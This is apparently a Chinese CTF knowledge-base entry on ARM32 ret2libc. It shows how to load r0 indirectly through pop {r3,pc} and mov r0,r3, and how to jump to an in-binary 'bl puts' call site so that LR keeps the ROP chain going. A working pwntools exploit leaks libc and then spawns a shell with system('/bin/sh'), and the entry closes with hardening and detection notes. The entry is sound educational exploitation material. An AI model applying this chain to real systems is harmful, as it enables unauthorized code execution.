---
id: binary-pwn-rop-arm32-ret2libc-bl-callsite-continuation
title: ARM32 ret2libc 续链：pop {pc} 直跳 puts@plt 因 LR 未设而崩溃，改用程序内 bl puts 调用点 + mov r0,r3 供参泄 libc
type: scenario
domain: binary
path: binary/pwn/rop
technique: arm32-ret2libc-bl-callsite-lr-continuation
tags:
- pwn
- arm
- arm32
- rop
- ret2libc
- gadget
- qemu
- ctf
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1039
  verified_at: '2026-12-10T10:38:57+08:00'
  notes: 已对照原文与图 01/06 核对：ROPgadget 仅 pop{fp,pc}/pop{r3,pc}/pop{r4,pc}/pop{r4-r10,pc} 四 gadget，IDA 中 mov r0,r3;pop{r11,pc}=0x10660、bl puts 调用点 0x105C0（后接 NOP;POP{R11,PC}）、reenter 0x105FC，与原文 exp 一致；直跳 PLT 与 BL 调用点续链的机制说明正确（ARM 返回走 LR），PoC 与原文链一致；无来源字段、未填 affected_versions 合理；未实际复现
url: /docs/binary/pwn/rop/binary-pwn-rop-arm32-ret2libc-bl-callsite-continuation/
draft: false
kb_aliases:
- ARM 调用点续链
- bl puts 调用点
- ARM ret2plt 崩溃
- pop {r3, pc}
- mov r0, r3 ; pop {r11, pc}
- ARM LR 续链
---

## 一句话结论

ARM32 栈溢出做 ret2libc 时，若没有 `pop {r0, ...}` 之类直控 `r0` 的 gadget，可以用 `pop {r3, pc}` 把参数值装入 `r3`、再用 `mov r0, r3; pop {r11, pc}` 搬进 `r0`；而调用 libc 函数不能直接把 `pc` 弹到 `puts@plt`——ARM 函数返回走 `LR` 而不是栈，直接跳 PLT 时 `LR` 还是旧值，函数返回即失控崩溃——应跳到程序内现成的 `bl puts` 调用点，由 `BL` 把 `LR` 设为紧随其后的续链条（本例 `nop; pop {r11, pc}`），函数返回后链继续。

## 原理

- **ARM32 调用约定**：前 4 个参数在 `r0`–`r3`，`bl` 相当于 `call`，把下一条指令地址写入 `LR`（`r14`）；函数返回 `bx lr`，返回地址来自 `LR` 而非栈（`pc` 相当于 `eip`，`sp` 相当于 `esp`）。
- **直跳 PLT 为什么崩**：用 ROP 弹栈把 `pc` 直接置为 `puts@plt` 时，`LR` 保留着之前 `bl read`/`bl printf` 的旧返回地址；`puts` 结束时 `bx lr` 跳回旧地址（此时栈与寄存器现场已被 payload 破坏），链无法继续，实测崩溃。因此「跳到函数入口」和「让函数按预期返回后继续链」在 ARM 上是两件事。
- **BL 调用点续链**：程序里调用过目标函数的正常代码，其 `bl puts` 之后往往紧跟可继续取 `pc` 的序列（本例 `NOP; POP {R11, PC}`）。跳到这条 `bl puts` 指令而不是 `puts@plt`：`BL` 执行时把 `LR` 写成其下一条指令地址，`puts` 返回正好落到 `nop; pop {r11, pc}`，弹栈继续链——相当于一次「自带返回地址的 call」。
- **r0 的间接控制**：本题 ROPgadget 只找到 `pop {fp, pc}`、`pop {r3, pc}`、`pop {r4, pc}`、`pop {r4-r10, pc}` 四个弹栈 gadget，没有 `pop {r0, ...}`；但二进制里存在 `mov r0, r3; pop {r11, pc}`（ROPgadget 未收录，IDA 中找到）。于是 `pop {r3, pc}` 先把 `puts@got` 装入 `r3`，再由这段 gadget 搬进 `r0` 并继续弹 `r11`/`pc`，完成 `puts(puts@got)` 的供参。
- **两段式**：第一轮泄 `puts` 真实地址算 libc 基址并回到输入函数；第二轮用同样供参方式跳 `system`，`r0` 槽换成 `/bin/sh`。最终跳 `system` 不再需要续链（交互 shell 已建立），若需要回收控制流则应再借 BL 调用点或先把 `LR` 设成弹栈 gadget。

## 触发条件

- ARM32（`arm-32-little`）动态链接 ELF，无 PIE（或已泄露代码基址）、无栈 canary，存在覆盖保存 `LR` 的栈溢出（本例 `read(0, buf, 0x64)` 写入 132 字节缓冲区，偏移 0x84）。
- 程序中不存在直控 `r0` 的 gadget，但存在「弹栈装 `r3`」+「`mov r0, r3` 后继续弹栈」的组合，以及至少一个 `bl <目标libc函数>` 的正常调用点（其后紧跟可续链的弹栈序列）。
- 目标函数（如 `puts`）可用来输出 GOT 表项泄 libc；已知目标 libc 或可用泄露值匹配版本。
- 本地用 `qemu-arm -L <arm sysroot> ./pwn` 运行，`gdb-multiarch` + `target remote :1234` 调试确认 gadget 现场。

## 利用步骤

1. `checksec`/反汇编确认无 PIE、无 canary，定位溢出处缓冲区到保存 `LR` 的偏移（本例 0x84）。
2. `ROPgadget --only "pop"` 列出全部弹栈 gadget；再在 IDA 里搜 `mov r0, r3` 等搬参序列及其后续弹栈出口，补足 ROPgadget 漏收的 gadget。
3. 反汇编目标函数（如 `puts`）的调用点，选一条 `bl <func>` 后紧跟 `nop; pop {r11, pc}`（或类似弹栈）的地址作为「调用 gadget」。
4. 第一轮 payload：`填充 + pop {r3,pc} + puts@got + mov_r0_r3 + 占位 + bl_puts_call_site + 占位 + 输入函数入口`；接收 `puts` 输出，计算 `libc_base = leak - libc.sym['puts']`。
5. 第二轮 payload：`填充 + pop {r3,pc} + binsh + mov_r0_r3 + 占位 + system`，触发后进入交互 shell。
6. 调试核验：在 `bl puts` 前确认 `r0` 指向 GOT 项；`puts` 返回后确认落到 `pop {r11, pc}` 并弹到输入函数。

## PoC

原文某题的核心链（地址为该题固定值，换题必须重新定位）：

```python
from pwn import *
context(os='linux', arch='arm', log_level='debug')
elf   = ELF('./pwn')
libc  = ELF('./libc.so.6')
p     = process(["qemu-arm", "-L", "/usr/arm-linux-gnueabi", "./pwn"])

pop_r3        = 0x000103a4   # pop {r3, pc}
mov_r0_r3     = 0x00010660   # mov r0, r3 ; pop {r11, pc}
call_puts     = 0x000105C0   # bl puts ; nop ; pop {r11, pc}
reenter       = 0x000105fc   # 重新进入输入函数的地址

# 第一轮：puts(puts@got) 泄 libc 后回到输入函数
p.send(b'a'*0x84 + p32(pop_r3) + p32(elf.got['puts']) + p32(mov_r0_r3) +
       p32(0xdeadbeef) + p32(call_puts) + p32(0xdeadbeef) + p32(reenter))
libc_base = u32(p.recvuntil(b'\x3f')[-4:]) - libc.sym['puts']

# 第二轮：system("/bin/sh")
binsh = libc_base + next(libc.search(b'/bin/sh\x00'))
p.send(b'a'*0x84 + p32(pop_r3) + p32(binsh) + p32(mov_r0_r3) +
       p32(0xdeadbeef) + p32(libc_base + libc.sym['system']))
p.interactive()
```

要点：`call_puts` 处必须是 `bl puts` 的指令地址而不是 `puts@plt`；`mov_r0_r3` 尾部会弹一个 `r11` 再取 `pc`，占位不能省。

## 变体与关联

- 变体：有 `pop {r0, r4, pc}` 时直接供参，见 [[binary-pwn-rop-arm32-stripped-ret2libc-pop-r0-static]]。
- 变体：无直控 r0 但可 `pop {r4-r10, pc}` 设 `r7`、再经 `mov r0, r7; blx r3` 合成调用，见 [[binary-pwn-rop-arm32-composed-gadget-r0-from-r7-blx-r3]]（`blx` 同样写 `LR` 使链可继续，但调用目标是寄存器间接而非静态调用点）。
- 变体：`__libc_csu_init` 循环 gadget 可一次设 `r0`–`r2`，见 [[binary-pwn-rop-arm32-ret2csu-csu-init-loop-gadget]]。
- 关联：ARM32 直跳后门不需要参数与续链，见 [[binary-pwn-stack-arm32-ret2win-backdoor-qemu]]；异构 qemu 调试见 [[code-analysis-dynamic-debugging-heterogeneous-arch-qemu-gdb-multiarch]]。

## 检测与防御

- 加固：开启栈 canary、PIE 与 Full RELRO，使溢出、地址固定与 GOT 读取均受限。
- 加固：ARMv8.5+ 的 BTI/PAC 提高 `bl`/`br` 目标劫持门槛；编译时减少 `mov r0, rX; pop {...}` 这类天然搬参 gadget 的裸出。
- 检测（分析侧）：栈上出现「gadget 地址 + GOT 表项 + 搬参 gadget + 调用点地址」四连是 ARM32 ret2libc 的典型链形；`bl <libc函数>` 调用点被从栈上作为返回目标直达也是异常信号（正常只会经 `bl` 进入并从 `LR` 返回）。
- 检测（运行时）：`pc` 落到文件内 `bl` 调用点、随后库函数以攻击者指定的 `r0` 返回并弹栈，属异常控制流。
